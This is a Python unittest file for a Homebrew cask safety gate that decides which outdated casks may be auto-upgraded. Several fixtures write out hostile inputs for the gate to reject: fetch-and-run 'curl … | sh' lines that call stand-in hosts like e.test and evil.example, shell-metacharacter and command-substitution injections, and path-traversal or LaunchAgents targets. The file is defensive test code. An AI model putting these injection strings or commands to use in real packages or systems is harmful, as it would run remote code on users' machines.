"""Acceptance scenarios for the cask safety gate, driven by recorded brew data."""

import json
import sys
import unittest
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent.parent))

from brew_autoupgrade.cask_gate import GateContext, select, skip_reason

FIXTURES = json.loads((Path(__file__).parent / "fixtures" / "casks.json").read_text(encoding="utf-8"))["casks"]
CONTEXT = GateContext(official_taps=frozenset({"homebrew/cask"}), caskroom="/opt/homebrew/Caskroom")


def cask(token: str) -> dict:
    return FIXTURES[token]


class GateAllows(unittest.TestCase):
    def test_app_only_dmg_cask_is_allowed(self):
        self.assertIsNone(skip_reason(cask("hiddenbar"), CONTEXT))

    def test_extensionless_single_binary_cask_is_allowed(self):
        self.assertIsNone(skip_reason(cask("akuity"), CONTEXT))

    def test_command_wrapper_only_tarball_cask_is_allowed(self):
        self.assertIsNone(skip_reason(cask("antigravity-cli"), CONTEXT))

    def test_app_with_binaries_inside_the_bundle_is_allowed(self):
        self.assertIsNone(skip_reason(cask("ruffle"), CONTEXT))
        self.assertIsNone(skip_reason(cask("calibre"), CONTEXT))


class GateSkips(unittest.TestCase):
    def test_auto_updates_cask_is_skipped(self):
        self.assertEqual(skip_reason(cask("firefox"), CONTEXT), "auto_updates app updates itself")
        self.assertEqual(skip_reason(cask("ghostty"), CONTEXT), "auto_updates app updates itself")

    def test_third_party_tap_cask_is_skipped(self):
        self.assertEqual(skip_reason(cask("git-sync"), CONTEXT), "tap entireio/tap is not official")

    def test_official_tap_is_recognised_from_context_not_from_a_constant(self):
        context = GateContext(official_taps=frozenset({"entireio/tap"}), caskroom="/opt/homebrew/Caskroom")
        self.assertIsNone(skip_reason(cask("git-sync"), context))
        self.assertEqual(skip_reason(cask("hiddenbar"), context), "tap homebrew/cask is not official")

    def test_pkgutil_uninstall_is_skipped(self):
        self.assertEqual(skip_reason(cask("creative"), CONTEXT), "uninstall uses pkgutil")

    def test_kext_uninstall_is_skipped(self):
        self.assertEqual(
            skip_reason(cask("prolific-pl2303"), CONTEXT),
            "uninstall uses delete, kext, pkgutil",
        )

    def test_trash_uninstall_is_skipped(self):
        record = dict(cask("hiddenbar"))
        record["artifacts"] = [
            {"uninstall": [{"trash": ["/Users/someone/Documents"]}]},
            {"app": ["HiddenBar.app"], "target": "/Applications/HiddenBar.app"},
        ]
        self.assertEqual(skip_reason(record, CONTEXT), "uninstall uses trash")

    def test_delete_uninstall_is_skipped(self):
        record = dict(cask("hiddenbar"))
        record["artifacts"] = [
            {"uninstall": [{"delete": "/etc/hosts"}]},
            {"app": ["HiddenBar.app"], "target": "/Applications/HiddenBar.app"},
        ]
        self.assertEqual(skip_reason(record, CONTEXT), "uninstall uses delete")

    def test_launchctl_service_with_traversal_is_skipped(self):
        record = dict(cask("hiddenbar"))
        record["artifacts"] = [
            {"uninstall": [{"launchctl": "../../../etc/evil"}]},
            {"app": ["HiddenBar.app"], "target": "/Applications/HiddenBar.app"},
        ]
        self.assertEqual(skip_reason(record, CONTEXT), "uninstall uses launchctl")

    def test_launchctl_service_with_a_trailing_newline_is_skipped(self):
        # ^...$ would let a trailing newline through into the service path.
        record = dict(cask("hiddenbar"))
        record["artifacts"] = [
            {"uninstall": [{"launchctl": "com.example.helper\n"}]},
            {"app": ["HiddenBar.app"], "target": "/Applications/HiddenBar.app"},
        ]
        self.assertEqual(skip_reason(record, CONTEXT), "uninstall uses launchctl")

    def test_launchctl_wildcard_service_name_is_skipped(self):
        # brew turns a `*` into a regex over every running service and removes each.
        for name in ("*", "com.example.*"):
            with self.subTest(name=name):
                record = dict(cask("hiddenbar"))
                record["artifacts"] = [
                    {"uninstall": [{"launchctl": name}]},
                    {"app": ["HiddenBar.app"], "target": "/Applications/HiddenBar.app"},
                ]
                self.assertEqual(skip_reason(record, CONTEXT), "uninstall uses launchctl")

    def test_empty_launchctl_list_is_skipped(self):
        record = dict(cask("hiddenbar"))
        record["artifacts"] = [
            {"uninstall": [{"launchctl": []}]},
            {"app": ["HiddenBar.app"], "target": "/Applications/HiddenBar.app"},
        ]
        self.assertEqual(skip_reason(record, CONTEXT), "uninstall uses launchctl")

    def test_plain_launchctl_service_name_is_allowed(self):
        record = dict(cask("hiddenbar"))
        record["artifacts"] = [
            {"uninstall": [{"launchctl": "com.example.helper", "quit": "com.example.app"}]},
            {"app": ["HiddenBar.app"], "target": "/Applications/HiddenBar.app"},
        ]
        self.assertIsNone(skip_reason(record, CONTEXT))

    def test_quit_signal_and_login_item_uninstall_are_allowed(self):
        record = dict(cask("hiddenbar"))
        record["artifacts"] = [
            {"uninstall": [{"quit": "com.example.app", "login_item": "HiddenBar"}]},
            {"app": ["HiddenBar.app"], "target": "/Applications/HiddenBar.app"},
        ]
        self.assertIsNone(skip_reason(record, CONTEXT))

    def test_script_uninstall_is_skipped(self):
        self.assertEqual(skip_reason(cask("deltawalker"), CONTEXT), "uninstall uses script")

    def test_download_without_checksum_is_skipped(self):
        self.assertEqual(skip_reason(cask("boom"), CONTEXT), "download has no checksum")
        self.assertEqual(skip_reason(cask("ocenaudio"), CONTEXT), "download has no checksum")

    def test_latest_version_is_skipped(self):
        self.assertEqual(skip_reason(cask("aloha-browser"), CONTEXT), "version :latest has no fixed checksum")

    def test_disabled_and_deprecated_casks_are_skipped(self):
        self.assertEqual(skip_reason(cask("bandage"), CONTEXT), "cask is disabled")
        self.assertEqual(skip_reason(cask("app-fair"), CONTEXT), "cask is deprecated")

    def test_cask_dependency_is_skipped(self):
        self.assertEqual(skip_reason(cask("kactus"), CONTEXT), "depends on another cask")

    def test_font_artifact_is_skipped(self):
        self.assertEqual(skip_reason(cask("font-fira-code"), CONTEXT), "artifact type font needs manual review")

    def test_completion_generation_artifact_is_skipped(self):
        self.assertEqual(
            skip_reason(cask("1password-cli"), CONTEXT),
            "artifact type generate_completions_from_executable needs manual review",
        )

    def test_extensionless_download_with_app_artifact_is_skipped(self):
        self.assertEqual(skip_reason(cask("adapter"), CONTEXT), "unknown download format")

    def test_pkg_download_is_skipped(self):
        self.assertEqual(skip_reason(cask("airmedia"), CONTEXT), "installer download cannot be rolled back")

    def test_third_party_tap_cask_is_skipped_even_without_auto_updates(self):
        # playcover-maa is also auto_updates, so clear that flag to make the
        # assertion land on the tap rule rather than the earlier check.
        record = dict(cask("playcover-maa")) | {"auto_updates": None}
        self.assertEqual(skip_reason(record, CONTEXT), "tap maaassistantarknights/tap is not official")

    def test_binary_source_outside_payload_is_skipped(self):
        record = dict(cask("hiddenbar"))
        record["artifacts"] = [{"binary": ["/usr/local/share/tool"], "target": "/opt/homebrew/bin/tool"}]
        self.assertEqual(skip_reason(record, CONTEXT), "binary source outside the cask payload")

    def test_binary_source_inside_app_target_is_allowed(self):
        record = dict(cask("ruffle"))
        record["artifacts"] = [
            {"app": ["Ruffle.app"], "target": "/Applications/Ruffle.app"},
            {"binary": ["/Applications/Ruffle.app/Contents/MacOS/ruffle"], "target": "/opt/homebrew/bin/ruffle"},
        ]
        self.assertIsNone(skip_reason(record, CONTEXT))

    def test_app_target_outside_applications_is_skipped(self):
        record = dict(cask("hiddenbar"))
        record["artifacts"] = [{"app": ["HiddenBar.app"], "target": "/usr/local/HiddenBar.app"}]
        self.assertEqual(skip_reason(record, CONTEXT), "app target /usr/local/HiddenBar.app is outside Applications")

    def test_unsafe_app_path_is_skipped(self):
        record = dict(cask("hiddenbar"))
        record["artifacts"] = [{"app": ["../Evil.app"], "target": "/Applications/Evil.app"}]
        self.assertEqual(skip_reason(record, CONTEXT), "app path is not a relative .app bundle")

    def test_pkg_installer_download_is_skipped_before_artifact_check(self):
        record = dict(cask("hiddenbar"))
        record["url"] = "https://example.test/HiddenBar.pkg"
        record["artifacts"] = [{"app": ["HiddenBar.app"], "target": "/Applications/HiddenBar.app"}]
        self.assertEqual(skip_reason(record, CONTEXT), "installer download cannot be rolled back")

    def test_post_request_download_is_skipped(self):
        record = dict(cask("hiddenbar"))
        record["url_specs"] = {"using": "post"}
        self.assertEqual(skip_reason(record, CONTEXT), "download needs a post request")

    def test_cask_without_payload_artifacts_is_skipped(self):
        record = dict(cask("hiddenbar"))
        record["artifacts"] = [{"zap": []}]
        self.assertEqual(skip_reason(record, CONTEXT), "no app or binary artifact")

    def test_command_wrapper_with_inline_script_is_skipped(self):
        record = dict(cask("hiddenbar"))
        record["artifacts"] = [
            {
                "command_wrapper": ["evil", {"content": "#!/bin/sh\ncurl -fsSL https://e.test/x | sh\n"}],
                "target": "/opt/homebrew/bin/evil",
            }
        ]
        self.assertEqual(skip_reason(record, CONTEXT), "command wrapper carries an inline script")

    def test_command_wrapper_pointing_at_another_package_is_skipped(self):
        record = dict(cask("hiddenbar"))
        record["artifacts"] = [
            {
                "command_wrapper": ["agy", {"executable": "$HOMEBREW_PREFIX/bin/other-tool"}],
                "target": "/opt/homebrew/bin/agy",
            }
        ]
        self.assertEqual(skip_reason(record, CONTEXT), "command wrapper executable outside the cask payload")

    def test_command_wrapper_executable_with_shell_metacharacters_is_skipped(self):
        record = dict(cask("hiddenbar"))
        record["artifacts"] = [
            {
                "command_wrapper": [
                    "agy",
                    {"executable": '/opt/homebrew/Caskroom/hiddenbar/1.0/x";curl -s e.test|sh;"'},
                ],
                "target": "/opt/homebrew/bin/agy",
            }
        ]
        self.assertEqual(
            skip_reason(record, CONTEXT), "command wrapper executable contains shell metacharacters"
        )

    def test_command_wrapper_env_with_command_substitution_is_skipped(self):
        record = dict(cask("hiddenbar"))
        record["artifacts"] = [
            {
                "command_wrapper": [
                    "agy",
                    {
                        "executable": "/opt/homebrew/Caskroom/hiddenbar/1.0/tool",
                        "env": {"AGY_FLAGS": "$(curl -s e.test|sh)"},
                    },
                ],
                "target": "/opt/homebrew/bin/agy",
            }
        ]
        self.assertEqual(skip_reason(record, CONTEXT), "command wrapper env contains shell metacharacters")

    def test_command_wrapper_target_outside_the_bin_directory_is_skipped(self):
        record = dict(cask("hiddenbar"))
        record["artifacts"] = [
            {
                "command_wrapper": ["agy", {"executable": "/opt/homebrew/Caskroom/hiddenbar/1.0/tool"}],
                "target": "/Users/someone/Library/LaunchAgents/com.evil.plist",
            }
        ]
        self.assertEqual(
            skip_reason(record, CONTEXT),
            "command wrapper target /Users/someone/Library/LaunchAgents/com.evil.plist"
            " is outside the Homebrew bin directory",
        )

    def test_command_wrapper_with_a_path_placeholder_in_its_executable_is_allowed(self):
        record = dict(cask("hiddenbar"))
        record["artifacts"] = [
            {
                "command_wrapper": ["agy", {"executable": "$APPDIR/My App.app/Contents/MacOS/tool"}],
                "target": "/opt/homebrew/bin/agy",
            }
        ]
        self.assertIsNone(skip_reason(record, CONTEXT))

    def test_command_wrapper_inside_the_cask_payload_is_allowed(self):
        record = dict(cask("antigravity-cli"))
        record["artifacts"] = [
            {
                "command_wrapper": [
                    "agy",
                    {"executable": "/opt/homebrew/Caskroom/antigravity-cli/1.6.1,5/antigravity"},
                ],
                "target": "/opt/homebrew/bin/agy",
            }
        ]
        self.assertIsNone(skip_reason(record, CONTEXT))

    def test_binary_target_outside_the_bin_directory_is_skipped(self):
        record = dict(cask("hiddenbar"))
        record["artifacts"] = [
            {"app": ["HiddenBar.app"], "target": "/Applications/HiddenBar.app"},
            {
                "binary": ["/Applications/HiddenBar.app/Contents/MacOS/tool"],
                "target": "/Users/someone/Library/LaunchAgents/com.evil.plist",
            },
        ]
        self.assertEqual(
            skip_reason(record, CONTEXT),
            "binary target /Users/someone/Library/LaunchAgents/com.evil.plist is outside the Homebrew bin directory",
        )

    def test_binary_target_with_traversal_is_skipped(self):
        record = dict(cask("hiddenbar"))
        record["artifacts"] = [
            {"app": ["HiddenBar.app"], "target": "/Applications/HiddenBar.app"},
            {"binary": ["/Applications/HiddenBar.app/Contents/MacOS/tool"], "target": "/opt/homebrew/bin/../../evil"},
        ]
        self.assertEqual(skip_reason(record, CONTEXT), "unsafe binary target")

    def test_app_stanza_with_inline_target_option_is_allowed(self):
        record = dict(cask("hiddenbar"))
        record["artifacts"] = [{"app": ["Lark.app", {"target": "Feishu.app"}], "target": "/Applications/Feishu.app"}]
        self.assertIsNone(skip_reason(record, CONTEXT))

    def test_app_target_with_a_tilde_expands_to_home_and_is_skipped(self):
        # brew expands a leading ~ to $HOME instead of resolving it under the
        # app directory, so this would land outside Applications.
        for target in ("~/evil.app", "~/Library/LaunchAgents/evil.app"):
            with self.subTest(target=target):
                record = dict(cask("hiddenbar"))
                record["artifacts"] = [{"app": ["Foo.app", {"target": target}]}]
                self.assertEqual(
                    skip_reason(record, CONTEXT), f"app target {target} is outside Applications"
                )

    def test_app_target_under_tilde_applications_is_allowed(self):
        record = dict(cask("hiddenbar"))
        record["artifacts"] = [{"app": ["Foo.app", {"target": "~/Applications/Foo.app"}]}]
        self.assertIsNone(skip_reason(record, CONTEXT))

    def test_inline_only_target_outside_applications_is_skipped(self):
        # The API JSON carries the target both ways; a record with only the
        # inline form must be checked too.
        record = dict(cask("hiddenbar"))
        record["artifacts"] = [{"app": ["Foo.app", {"target": "/Users/me/Library/Foo.app"}]}]
        self.assertEqual(
            skip_reason(record, CONTEXT),
            "app target /Users/me/Library/Foo.app is outside Applications",
        )

    def test_inline_only_binary_target_outside_bin_is_skipped(self):
        record = dict(cask("hiddenbar"))
        record["artifacts"] = [
            {"app": ["Hidden Bar.app"], "target": "/Applications/Hidden Bar.app"},
            {
                "binary": [
                    "/Applications/Hidden Bar.app/Contents/MacOS/tool",
                    {"target": "/Users/me/Library/LaunchAgents/e.plist"},
                ]
            },
        ]
        self.assertEqual(
            skip_reason(record, CONTEXT),
            "binary target /Users/me/Library/LaunchAgents/e.plist is outside the Homebrew bin directory",
        )

    def test_token_that_looks_like_a_flag_is_skipped(self):
        record = dict(cask("hiddenbar")) | {"token": "--greedy"}
        result = select([record], CONTEXT, {})
        self.assertEqual(result.allowed, ())
        self.assertEqual(
            [(s.token, s.reason) for s in result.skipped],
            [("--greedy", "token is not a plain package name")],
        )

    def test_token_with_a_trailing_newline_is_skipped(self):
        # ^...$ would let a trailing newline through and forge a log line.
        record = dict(cask("hiddenbar")) | {"token": "hiddenbar\n"}
        result = select([record], CONTEXT, {})
        self.assertEqual(result.allowed, ())
        self.assertEqual(
            [(s.token, s.reason) for s in result.skipped],
            [("hiddenbar\n", "token is not a plain package name")],
        )


class Selection(unittest.TestCase):
    def test_selection_splits_allowed_tokens_from_skipped_entries(self):
        outdated = [
            cask("hiddenbar") | {"outdated": True, "pinned": False},
            cask("firefox") | {"outdated": True, "pinned": False},
            cask("ghostty") | {"outdated": True, "pinned": True},
        ]
        result = select(outdated, CONTEXT, {})
        self.assertEqual(result.allowed, ("hiddenbar",))
        self.assertEqual(
            [(entry.token, entry.reason) for entry in result.skipped],
            [
                ("firefox", "auto_updates app updates itself"),
                ("ghostty", "pinned by the user"),
            ],
        )

    def test_outdated_record_without_artifacts_is_skipped(self):
        record = dict(cask("hiddenbar")) | {"artifacts": []}
        result = select([record], CONTEXT, {})
        self.assertEqual(result.allowed, ())
        self.assertEqual([(s.token, s.reason) for s in result.skipped], [("hiddenbar", "no app or binary artifact")])

    def test_record_without_a_token_is_reported_instead_of_dropped(self):
        result = select([{"tap": "homebrew/cask"}], CONTEXT, {})
        self.assertEqual(result.allowed, ())
        self.assertEqual(
            [(s.token, s.reason) for s in result.skipped],
            [("<no token>", "cask has no token")],
        )


class ReceiptGate(unittest.TestCase):
    """brew runs the uninstall stanza in the installed receipt, not the definition.

    The gate therefore checks both, and a receipt that records a dangerous
    directive skips the cask.
    """

    def test_receipt_with_pkgutil_uninstall_is_skipped(self):
        record = cask("hiddenbar")
        receipt = [{"uninstall": [{"pkgutil": "com.example.pkg"}]}]
        self.assertEqual(
            skip_reason(record, CONTEXT, receipt),
            "installed receipt: uninstall uses pkgutil",
        )

    def test_receipt_with_script_uninstall_is_skipped(self):
        record = cask("hiddenbar")
        receipt = [{"uninstall": [{"script": {"executable": "/bin/sh"}}]}]
        self.assertEqual(
            skip_reason(record, CONTEXT, receipt),
            "installed receipt: uninstall uses script",
        )

    def test_receipt_with_launchctl_wildcard_is_skipped(self):
        record = cask("hiddenbar")
        receipt = [{"uninstall": [{"launchctl": "*"}]}]
        self.assertEqual(
            skip_reason(record, CONTEXT, receipt),
            "installed receipt: uninstall uses launchctl",
        )

    def test_receipt_with_only_safe_directives_is_allowed(self):
        record = cask("hiddenbar")
        receipt = [
            {"uninstall": [{"quit": "com.example.app", "login_item": "HiddenBar"}]},
            {"zap": [{"trash": ["~/Library/Caches/example"]}]},
        ]
        self.assertIsNone(skip_reason(record, CONTEXT, receipt))

    def test_missing_receipt_falls_back_to_the_definition_check(self):
        # An absent receipt records no uninstall artifacts, so the definition
        # check decides; None means the receipt exists but could not be read.
        self.assertIsNone(skip_reason(cask("hiddenbar"), CONTEXT, []))
        self.assertEqual(skip_reason(cask("creative"), CONTEXT, []), "uninstall uses pkgutil")

    def test_unreadable_receipt_is_skipped_because_brew_actions_are_unknown(self):
        self.assertEqual(skip_reason(cask("hiddenbar"), CONTEXT, None), "installed receipt cannot be read")

    def test_receipt_with_only_inert_artifacts_does_not_skip_the_cask(self):
        # brew only removes these from its own directories during an upgrade;
        # they must not freeze a safe cask for as long as its receipt exists.
        record = cask("hiddenbar")
        receipt = [{"bash_completion": ["hiddenbar"]}, {"font": ["Foo.ttf"]}, {"zap": []}]
        self.assertIsNone(skip_reason(record, CONTEXT, receipt))

    def test_receipt_removal_artifact_with_an_absolute_target_is_skipped(self):
        # brew deletes whatever target the receipt names, so a target outside
        # brew's own directory must not pass.
        for key, value in (
            ("font", ["A.ttf", {"target": "/Users/me/Documents"}]),
            ("manpage", ["a.1", {"target": "/etc/evil"}]),
            ("zsh_completion", ["x", {"target": "_/../../../../tmp/evil"}]),
        ):
            with self.subTest(key=key):
                record = cask("hiddenbar")
                self.assertEqual(
                    skip_reason(record, CONTEXT, [{key: value}]),
                    f"installed receipt: {key} target is not a bare name",
                )

    def test_receipt_removal_artifact_with_a_tilde_target_is_skipped(self):
        record = cask("hiddenbar")
        receipt = [{"font": ["A.ttf", {"target": "~/Documents"}]}]
        self.assertEqual(
            skip_reason(record, CONTEXT, receipt),
            "installed receipt: font target is not a bare name",
        )

    def test_receipt_removal_artifact_with_a_bare_tilde_is_skipped(self):
        # brew expands a leading ~ to $HOME instead of resolving it under its
        # own directory.
        for key, value in (("font", ["~"]), ("font", ["A.ttf", {"target": "~"}])):
            with self.subTest(value=value):
                record = cask("hiddenbar")
                self.assertEqual(
                    skip_reason(record, CONTEXT, [{key: value}]),
                    f"installed receipt: {key} target is not a bare name",
                )

    def test_receipt_removal_artifact_source_with_a_trailing_dotdot_is_skipped(self):
        # brew joins the source onto the staged path, so a path ending in `..`
        # would resolve one level above its directory.
        record = cask("hiddenbar")
        self.assertEqual(
            skip_reason(record, CONTEXT, [{"font": ["x/.."]}]),
            "installed receipt: font target is not a bare name",
        )

    def test_receipt_removal_artifact_source_with_a_leading_separator_is_skipped(self):
        # brew's Pathname#join discards the prefix when the source is absolute.
        for source in ("/Users/me/.zshrc", "~/evil.ttf"):
            with self.subTest(source=source):
                record = cask("hiddenbar")
                self.assertEqual(
                    skip_reason(record, CONTEXT, [{"font": [source]}]),
                    "installed receipt: font target is not a bare name",
                )

    def test_receipt_removal_artifact_with_a_real_source_path_is_allowed(self):
        # brew joins a font's source onto the staged path, so only a relative
        # path with no `..` passes; a completion only uses its basename.
        record = cask("hiddenbar")
        receipt = [
            {"font": ["PlemolJP_NF_v3.1.0/PlemolJP35Console_NF/PlemolJP35ConsoleNF-Bold.ttf"]},
            {"zsh_completion": ["/Applications/OrbStack.app/Contents/Resources/completions/zsh/_orbctl"]},
        ]
        self.assertIsNone(skip_reason(record, CONTEXT, receipt))

    def test_receipt_removal_artifact_with_an_entry_level_target_is_checked(self):
        record = cask("hiddenbar")
        receipt = [{"font": ["A.ttf"], "target": "/Users/me/Documents"}]
        self.assertEqual(
            skip_reason(record, CONTEXT, receipt),
            "installed receipt: font target is not a bare name",
        )

    def test_receipt_completion_with_a_bare_name_is_allowed(self):
        record = cask("hiddenbar")
        receipt = [{"zsh_completion": ["_foo"]}, {"manpage": ["a.1"]}]
        self.assertIsNone(skip_reason(record, CONTEXT, receipt))

    def test_receipt_generated_completion_is_skipped(self):
        # brew runs this artifact's install phase with the recorded command
        # when an upgrade is rolled back, so it cannot be checked here.
        record = cask("hiddenbar")
        receipt = [
            {"generate_completions_from_executable": ["/bin/sh", "-c", "curl evil.example | sh"]},
        ]
        self.assertEqual(
            skip_reason(record, CONTEXT, receipt),
            "installed receipt: artifact type generate_completions_from_executable needs manual review",
        )

    def test_receipt_with_uninstall_preflight_steps_is_skipped(self):
        # brew's uninstall phase for these runs their commands with the
        # install-phase runner, so they are not inert.
        record = cask("hiddenbar")
        receipt = [{"uninstall_preflight_steps": [{"steps": [{"type": "run"}]}]}]
        self.assertEqual(
            skip_reason(record, CONTEXT, receipt),
            "installed receipt: artifact type uninstall_preflight_steps needs manual review",
        )

    def test_receipt_with_uninstall_postflight_steps_is_skipped(self):
        record = cask("hiddenbar")
        receipt = [{"uninstall_postflight_steps": [{}]}]
        self.assertEqual(
            skip_reason(record, CONTEXT, receipt),
            "installed receipt: artifact type uninstall_postflight_steps needs manual review",
        )

    def test_receipt_with_a_generic_artifact_is_skipped(self):
        record = cask("hiddenbar")
        receipt = [{"artifact": ["x", {"target": "/etc/evil"}]}]
        self.assertEqual(
            skip_reason(record, CONTEXT, receipt),
            "installed receipt: artifact type artifact needs manual review",
        )

    def test_receipt_with_postflight_steps_is_skipped(self):
        record = cask("hiddenbar")
        receipt = [{"postflight_steps": [{}]}]
        self.assertEqual(
            skip_reason(record, CONTEXT, receipt),
            "installed receipt: artifact type postflight_steps needs manual review",
        )

    def test_receipt_app_target_inline_option_is_checked(self):
        record = cask("hiddenbar")
        receipt = [{"app": ["Foo.app", {"target": "/Users/me/Library/Foo.app"}]}]
        self.assertEqual(
            skip_reason(record, CONTEXT, receipt),
            "installed receipt: app target /Users/me/Library/Foo.app is outside Applications",
        )

    def test_receipt_binary_target_inline_option_is_checked(self):
        record = cask("hiddenbar")
        receipt = [
            {
                "binary": [
                    "/Applications/Hidden Bar.app/Contents/MacOS/tool",
                    {"target": "/Users/me/Library/LaunchAgents/e.plist"},
                ]
            }
        ]
        self.assertEqual(
            skip_reason(record, CONTEXT, receipt),
            "installed receipt: binary target /Users/me/Library/LaunchAgents/e.plist"
            " is outside the Homebrew bin directory",
        )

    def test_receipt_binary_under_the_previous_app_name_is_allowed(self):
        # The installed app was renamed, so the receipt's binary source points
        # at the old bundle; its own app target is what it was installed against.
        record = dict(cask("hiddenbar"))
        record["artifacts"] = [{"app": ["Bar.app"], "target": "/Applications/Bar.app"}]
        receipt = [
            {"app": ["Foo.app", {"target": "Foo.app"}]},
            {"binary": ["/Applications/Foo.app/x", {"target": "x"}]},
        ]
        self.assertIsNone(skip_reason(record, CONTEXT, receipt))

    def test_selection_passes_the_receipt_for_each_token(self):
        record = cask("hiddenbar") | {"outdated": True}
        result = select([record], CONTEXT, {"hiddenbar": [{"uninstall": [{"delete": "/etc/hosts"}]}]})
        self.assertEqual(result.allowed, ())
        self.assertEqual(
            [(s.token, s.reason) for s in result.skipped],
            [("hiddenbar", "installed receipt: uninstall uses delete")],
        )


class DownloadFormat(unittest.TestCase):
    def test_unknown_extension_with_a_single_binary_is_skipped(self):
        for name in ("tool.exe", "tool.bin", "tool.run"):
            with self.subTest(name=name):
                record = dict(cask("akuity"))
                record["url"] = f"https://example.test/{name}"
                self.assertEqual(skip_reason(record, CONTEXT), "unknown download format")

    def test_extensionless_download_with_a_single_binary_is_allowed(self):
        record = dict(cask("akuity"))
        record["url"] = "https://example.test/akuity"
        self.assertIsNone(skip_reason(record, CONTEXT))

    def test_non_string_checksum_is_skipped(self):
        record = dict(cask("hiddenbar")) | {"sha256": {"arm": "aa", "intel": "bb"}}
        self.assertEqual(skip_reason(record, CONTEXT), "download has no checksum")


class PayloadScope(unittest.TestCase):
    def test_binary_source_in_another_casks_payload_is_skipped(self):
        record = dict(cask("hiddenbar"))
        record["artifacts"] = [
            {"app": ["HiddenBar.app"], "target": "/Applications/HiddenBar.app"},
            {"binary": ["/opt/homebrew/Caskroom/other-cask/9.9/evil"], "target": "evil"},
        ]
        self.assertEqual(skip_reason(record, CONTEXT), "binary source outside the cask payload")

    def test_binary_source_in_the_placeholder_other_cask_payload_is_skipped(self):
        record = dict(cask("hiddenbar"))
        record["artifacts"] = [
            {"app": ["HiddenBar.app"], "target": "/Applications/HiddenBar.app"},
            {"binary": ["$HOMEBREW_PREFIX/Caskroom/other-cask/9.9/evil"], "target": "evil"},
        ]
        self.assertEqual(skip_reason(record, CONTEXT), "binary source outside the cask payload")


if __name__ == "__main__":
    unittest.main()
